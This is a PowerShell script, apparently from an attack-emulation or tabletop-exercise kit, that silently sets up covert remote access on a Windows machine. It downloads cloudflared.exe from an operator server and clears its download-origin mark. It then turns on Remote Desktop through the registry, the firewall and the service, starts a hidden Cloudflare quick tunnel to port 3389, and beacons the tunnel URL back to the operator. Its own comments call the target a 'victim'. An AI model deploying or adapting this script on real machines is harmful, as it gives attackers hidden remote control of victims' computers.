# ttx/rmm/cloudflared/install.ps1 - Cloudflared RDP tunnel, SILENT variant
# Dot-sourced by rmm.ps1 (the tool-agnostic loader): $Base, $BeaconUrl, $Log
# and the Beacon() function are already in scope when this runs.
#
# Downloads cloudflared.exe, verifies RDP is reachable on localhost:3389,
# starts a quick tunnel pointed at the RDP listener, scrapes the tunnel URL,
# and beacons it home. The operator connects via:
#   cloudflared access rdp --hostname <tunnel-url> --url localhost:<local-port>
# then points an RDP client at localhost:<local-port>.

$Url   = "$Base/rmm/cloudflared/cloudflared.exe"
$File  = "$env:PUBLIC\cloudflared.exe"
$Check = 'cloudflared'
$Desc  = 'Cloudflared RDP tunnel (silent)'

# Already running (e.g. reused victim)? Report and skip.
$WasRunning = [bool](Get-Process -Name $Check -ErrorAction SilentlyContinue)

if ($WasRunning) {
  Add-Content $Log "$(Get-Date -f s)  already running - skipping launch"
  Beacon 'cloudflared-already-running'
  return
}

# Download if not present + clear MOTW
if (-not (Test-Path $File)) {
  try {
    Invoke-WebRequest -Uri $Url -OutFile $File -UseBasicParsing
    Add-Content $Log "$(Get-Date -f s)  downloaded $Url"
  } catch {
    Beacon 'cloudflared-download-failed'
    Add-Content $Log "$(Get-Date -f s)  ERROR: download failed: $_"
    return
  }
}
Unblock-File $File

if (-not (Test-Path $File)) {
  Beacon 'cloudflared-download-failed'
  Add-Content $Log "$(Get-Date -f s)  ERROR: downloaded exe missing"
  return
}

# Check whether RDP is listening on 3389 before starting the tunnel.
# Remote Desktop may be disabled on some Windows editions or by policy.
$RdpReady = $false
try {
  $tcp = New-Object Net.Sockets.TcpClient
  $tcp.Connect('127.0.0.1', 3389)
  $RdpReady = $tcp.Connected
  $tcp.Close()
} catch {}

if (-not $RdpReady) {
  Beacon 'cloudflared-rdp-unavailable'
  Add-Content $Log "$(Get-Date -f s)  RDP is not listening on localhost:3389 - attempting to enable"

  # Try to enable RDP via registry + start the service. This requires
  # admin rights (Ctrl+Shift+Enter from Run dialog). If it fails, the
  # tunnel is started anyway pointed at 3389 in case RDP comes up later.
  try {
    Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server' `
      -Name 'fDenyTSConnections' -Value 0 -Force
    Enable-NetFirewallRule -DisplayGroup 'Remote Desktop' -ErrorAction SilentlyContinue
    Start-Service -Name 'TermService' -ErrorAction SilentlyContinue
    Add-Content $Log "$(Get-Date -f s)  enabled RDP via registry + started TermService"
    Beacon 'cloudflared-rdp-enabled'
  } catch {
    Add-Content $Log "$(Get-Date -f s)  could not enable RDP (may lack admin): $_"
  }
}

# Start the quick tunnel pointed at RDP. Cloudflared writes the URL to
# stderr, so capture both streams. Run in a background job so the script
# can scrape the URL and continue.
Beacon 'cloudflared-tunnel-launch'
$LogFile = "$env:PUBLIC\cloudflared-tunnel.log"
Start-Process $File -ArgumentList 'tunnel','--url','rdp://localhost:3389' `
  -WindowStyle Hidden -RedirectStandardError $LogFile
Add-Content $Log "$(Get-Date -f s)  launched $Desc"

# Poll for the tunnel URL in cloudflared's output (trycloudflare.com domain)
$TunnelUrl = ''
for ($i = 0; $i -lt 30; $i++) {
  Start-Sleep -Seconds 5
  if (Test-Path $LogFile) {
    $lines = Get-Content $LogFile -ErrorAction SilentlyContinue
    $match = $lines | Select-String -Pattern 'https://[a-z0-9-]+\.trycloudflare\.com' |
             Select-Object -First 1
    if ($match) {
      $TunnelUrl = ($match.Matches[0].Value)
      break
    }
  }
  # Also verify the process is still alive
  if (-not (Get-Process -Name $Check -ErrorAction SilentlyContinue)) {
    Beacon 'cloudflared-tunnel-crashed'
    Add-Content $Log "$(Get-Date -f s)  cloudflared process exited before tunnel was established"
    return
  }
}

if ($TunnelUrl) {
  Beacon 'cloudflared-tunnel-active'
  Beacon "cloudflared-url-$TunnelUrl"
  Add-Content $Log "$(Get-Date -f s)  tunnel active: $TunnelUrl"
  Add-Content $Log "$(Get-Date -f s)  connect: cloudflared access rdp --hostname $TunnelUrl --url localhost:LOCAL_PORT"
} else {
  Beacon 'cloudflared-notready'
  Add-Content $Log "$(Get-Date -f s)  tunnel URL not found after 2.5 min"
}
